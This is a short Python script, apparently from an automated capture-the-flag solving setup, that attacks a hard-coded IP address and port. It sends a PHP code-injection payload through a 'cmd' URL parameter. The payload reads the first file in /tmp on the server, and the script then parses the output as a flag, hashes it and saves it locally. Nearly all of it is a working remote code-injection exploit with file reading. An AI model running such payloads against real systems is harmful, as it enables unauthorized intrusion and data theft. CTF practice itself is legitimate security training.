import urllib.request, urllib.parse, hashlib, re, json, io
T="http://211.103.180.146:34520/"
def raw(v):
    url=T+"?cmd="+urllib.parse.quote(v, safe="")
    r=urllib.request.urlopen(url, timeout=25)
    return r.read()
v="print('['.file_get_contents(glob('/tmp/*')[0]).']')?>X"
b=raw(v)
out=b.split(b"?>")[-1]
print("payload:", v)
print("raw tail bytes:", out)
print("hex:", out.hex())
m=re.search(rb"\[([^\]]*)\]", out)
flag=m.group(1).decode()
print("EXTRACTED FLAG:", repr(flag), "len=", len(flag))
print("sha256:", hashlib.sha256(flag.encode()).hexdigest())
open(r"D:\AI\dsh\dsh-ctf-mode\kb\tmp-eval\flag_raw.txt","w",encoding="utf-8").write(flag)
# candidate normalized forms for comparison
cands={"as-is":flag,
       "flag{...}":("flag{"+flag[5:]+"}") if flag.startswith("flag_") else None,
       "upper":flag.upper()}
print(json.dumps(cands, ensure_ascii=False))
